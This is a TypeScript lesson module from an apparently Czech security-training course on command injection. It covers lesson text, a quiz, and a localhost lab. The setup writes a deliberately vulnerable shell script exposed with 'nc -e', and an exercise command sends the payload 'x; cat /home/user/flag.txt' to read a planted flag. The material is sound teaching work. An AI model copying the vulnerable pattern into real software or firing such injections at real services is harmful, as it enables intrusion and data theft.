import type { Module } from '../types'

/* ÚROVEŇ 3 — Kápo · Modul 2: Injection a zneužití v laboratoři */
const INJ_SETUP =
  `echo "FLAG-0HERO-INJECTION" > "$HOME/flag.txt"; printf '#!/bin/sh\\nread HOST\\nsh -c "echo pinguji $HOST"\\n' > "$HOME/ping.sh"; chmod +x "$HOME/ping.sh"`

export const l3module2: Module = {
  id: 'l3-m2',
  level: 3,
  title: 'Modul 2 · Injection',
  blurb: 'Když služba bez rozmyslu pustí tvůj vstup do příkazu nebo dotazu.',
  lessons: [
    {
      id: 'l3-m2-injekce',
      level: 3,
      moduleId: 'l3-m2',
      title: 'Command injection',
      subtitle: 'Modul 2 · Injection',
      minutes: 12,
      schema: 'injection',
      cards: [
        {
          heading: 'Vstup, který se stane příkazem',
          body: [
            '**Injection** znamená, že tvůj vstup služba omylem vyhodnotí jako kód místo jako data. U **SQL injection** je to databázový dotaz, u **command injection** systémový příkaz.',
            'Klasika: web má funkci „ping" a spustí `ping $adresa`. Když místo adresy pošleš `x; cat tajne`, služba spustí `ping x` **a pak** `cat tajne`. Středník oddělí příkazy — a ty jsi uvnitř.',
          ],
        },
        {
          heading: 'Cvičný cíl',
          body: [
            'Postavíme ti zranitelnou „ping" službu na `127.0.0.1:9090`, která bez rozmyslu pustí tvůj vstup do shellu. Přes injekci z ní dostaneš vlajku, ke které bys normálně neměl.',
          ],
        },
      ],
      why: [
        'Injection je roky na špici OWASP Top 10, protože je ničivá: z obyčejného vstupního pole se dá přečíst databáze nebo ovládnout celý server. A vzniká jediným neošetřeným vstupem.',
      ],
      defense: [
        'Nikdy neskládej příkazy ani SQL dotazy slepováním vstupu. Používej parametrizované dotazy a bezpečná API, vstup striktně validuj. Zlaté pravidlo: odděluj data od kódu.',
      ],
      exercise: {
        id: 'ex-l3-injekce',
        title: 'Propašuj příkaz',
        brief: [
          'Nastartuj zranitelnou „ping" službu, pošli jí nejdřív normální adresu, a pak přes `;` propašuj vlastní příkaz, který ti přečte vlajku. Spouštěj příkazy po jednom.',
        ],
        commands: [
          { cmd: 'nc -lk -p 9090 -e ~/ping.sh &', note: 'Zranitelná ping služba na portu 9090.' },
          { cmd: `printf 'seznam.cz\\n' | nc -w 2 127.0.0.1 9090`, note: 'Normální použití — „pinguje" adresu.' },
          { cmd: `printf 'x; cat /home/user/flag.txt\\n' | nc -w 2 127.0.0.1 9090 | tee ~/pwn.txt`, note: 'Injekce — středník propašuje druhý příkaz.' },
          { cmd: 'cat ~/pwn.txt', note: 'Vlajka, kterou jsi neměl vidět.' },
        ],
        hints: [
          'Nejdřív spusť službu, pak posílej vstupy.',
          'Středník `;` ukončí první příkaz a za ním spustíš svůj — `x; cat /home/user/flag.txt`.',
        ],
        setup: INJ_SETUP,
        check: 'grep -q "FLAG-0HERO-INJECTION" "$HOME/pwn.txt" 2>/dev/null',
        successMessage: 'Propašoval jsi vlastní příkaz do služby a vytáhl vlajku — reálná command injection. Tohle je jedna z nejničivějších děr vůbec.',
      },
      quiz: {
        questions: [
          {
            q: 'Co je command injection?',
            choices: [
              { text: 'Tvůj vstup služba vyhodnotí jako příkaz místo jako data', correct: true, explain: 'Přesně — vstup unikne do shellu.' },
              { text: 'Vstříknutí viru injekcí', correct: false, explain: ':)' },
              { text: 'Rychlejší zadávání', correct: false, explain: 'Ne.' },
            ],
          },
          {
            q: 'Jak se injection brání?',
            choices: [
              { text: 'Oddělit data od kódu — parametrizované dotazy, validace, neslepovat vstup', correct: true, explain: 'Ano — to je jádro obrany.' },
              { text: 'Delším heslem', correct: false, explain: 'Nesouvisí.' },
              { text: 'Nedá se', correct: false, explain: 'Dá — oddělením dat a kódu.' },
            ],
          },
        ],
      },
    },
  ],
}
